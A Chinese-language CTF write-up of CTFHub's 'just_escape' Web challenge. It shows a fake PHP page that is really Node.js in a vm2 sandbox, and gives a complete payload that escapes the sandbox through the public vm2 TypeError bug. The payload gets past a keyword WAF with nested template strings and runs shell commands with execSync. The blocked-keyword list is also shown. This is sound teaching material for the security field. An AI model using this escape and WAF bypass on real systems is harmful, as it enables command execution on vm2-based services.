---
layout: null
---

### 题目名称：just_escape

题目来源：CTFHub（原题：2020-数字中国创新大赛虎符网络安全赛道-Web-just_escape）

题目类别：Web

题目描述：

![just_escape 首页](Ch-ph-wp32-1.jpg)

页面标题是「性感代码，在线运行」，副标题写着「当然你休想拿到我的 shell XD」。

页面上有两个 Demo：输入 (2+6-7)/3 会输出 0.3333333333333333，输入 new Date(); 会输出 Fri Nov 22 2019 ... GMT+0800 (China Standard Time)，Demo 下面还有一句「真的是 PHP 嘛」。

访问 run.php，不带参数时会打印源码：

```php
<?php
if ( array_key_exists( "code", $_GET ) && $_GET[ 'code' ] != NULL ) {
    $code = $_GET['code'];
    echo eval(code);
} else {
    highlight_file(__FILE__);
}
?>
```

### 解题思路

源码里 eval(code) 连 $ 都没有，code 只是个裸的字面量，正常 PHP 根本不会这么写；再加上响应头是 X-Powered-By: Express，new Date() 又返回 JS 的日期格式，可以确定这不是 PHP，而是 Node.js。

用 Error().stack 试一下，报错里出现了 vm.js 和 /app/node_modules/vm2/lib/main.js，说明代码跑在 vm2 沙箱里。vm2 有个公开的逃逸 POC（issue #225）：把 get_process 挂到 TypeError.prototype 上，再用一个宿主对象的 TypeError 把 process 带出来。

但直接打会被 WAF 拦，页面会返回一个键盘的 ASCII 图案和 Happy Hacking。探测下来 WAF 拦了 for、while、process、exec、eval、constructor、prototype、Function、加号、单双引号。

绕过办法是用嵌套的模板字符串：把 prototype 写成 `${`${`prototyp`}e`}`，WAF 只看到 prototyp 和 e 两段，拼起来还是 prototype。模板字符串还能避开被拦的加号，也避开了引号。

把所有被拦的关键词都这么拆开，再加上两个坑：Buffer.from 里的 from 含 for 要用 Buffer.alloc(0) 代替，execSync 里的 exec 要拆成 `${`${`exe`}cSync`}`。

### 详细步骤

1. 打开页面，Demo 里 new Date() 返回的是 JS 日期格式，提示「真的是 PHP 嘛」

2. 访问 run.php 拿源码，发现 eval(code) 里的 code 没有 $，且响应头是 Express，确认是 Node.js

3. 用 Error().stack 确认沙箱

    ```
    /run.php?code=Error().stack
    ```

    报错里出现 at Script.runInContext (vm.js:131:20) 和 /app/node_modules/vm2/lib/main.js，确定是 vm2

4. 直接上 vm2 的逃逸 POC，被 WAF 拦，页面返回键盘图案和 Happy Hacking

5. 探测 WAF 关键字，发现拦了

    ```
    for  while  process  exec  eval  constructor  prototype  Function  +  "  '
    ```

6. 用嵌套模板字符串把关键字拆开

    ```js
    `${`${`prototyp`}e`}`
    ```

    WAF 看到的是 prototyp 和 e，拼起来还是 prototype。所有关键字同理

7. 拼出完整 payload，执行 ls /

    ```
    /run.php?code=(function(){TypeError[`${`${`prototyp`}e`}`][`${`${`get_proce`}ss`}`]=f=>f[`${`${`constructo`}r`}`](`${`${`return this.proce`}ss`}`)();try{Object.preventExtensions(Buffer.alloc(0)).a=1;}catch(e){return e[`${`${`get_proce`}ss`}`](()=>{}).mainModule[`${`${`requir`}e`}`](`${`${`child_proce`}ss`}`)[`${`${`exe`}cSync`}`](`ls /`).toString();}})()
    ```

    返回 app bin boot dev etc flag home ...，根目录下有个 flag

8. 把命令换成 cat /flag

    ```
    /run.php?code=(function(){TypeError[`${`${`prototyp`}e`}`][`${`${`get_proce`}ss`}`]=f=>f[`${`${`constructo`}r`}`](`${`${`return this.proce`}ss`}`)();try{Object.preventExtensions(Buffer.alloc(0)).a=1;}catch(e){return e[`${`${`get_proce`}ss`}`](()=>{}).mainModule[`${`${`requir`}e`}`](`${`${`child_proce`}ss`}`)[`${`${`exe`}cSync`}`](`cat /flag`).toString();}})()
    ```

    页面返回 ctfhub{2addb747e19f220f8939d4d7}，获得flag

### Payload

```
/run.php?code=(function(){TypeError[`${`${`prototyp`}e`}`][`${`${`get_proce`}ss`}`]=f=>f[`${`${`constructo`}r`}`](`${`${`return this.proce`}ss`}`)();try{Object.preventExtensions(Buffer.alloc(0)).a=1;}catch(e){return e[`${`${`get_proce`}ss`}`](()=>{}).mainModule[`${`${`requir`}e`}`](`${`${`child_proce`}ss`}`)[`${`${`exe`}cSync`}`](`cat /flag`).toString();}})()
```

### flag

ctfhub{2addb747e19f220f8939d4d7}

### 总结&反思
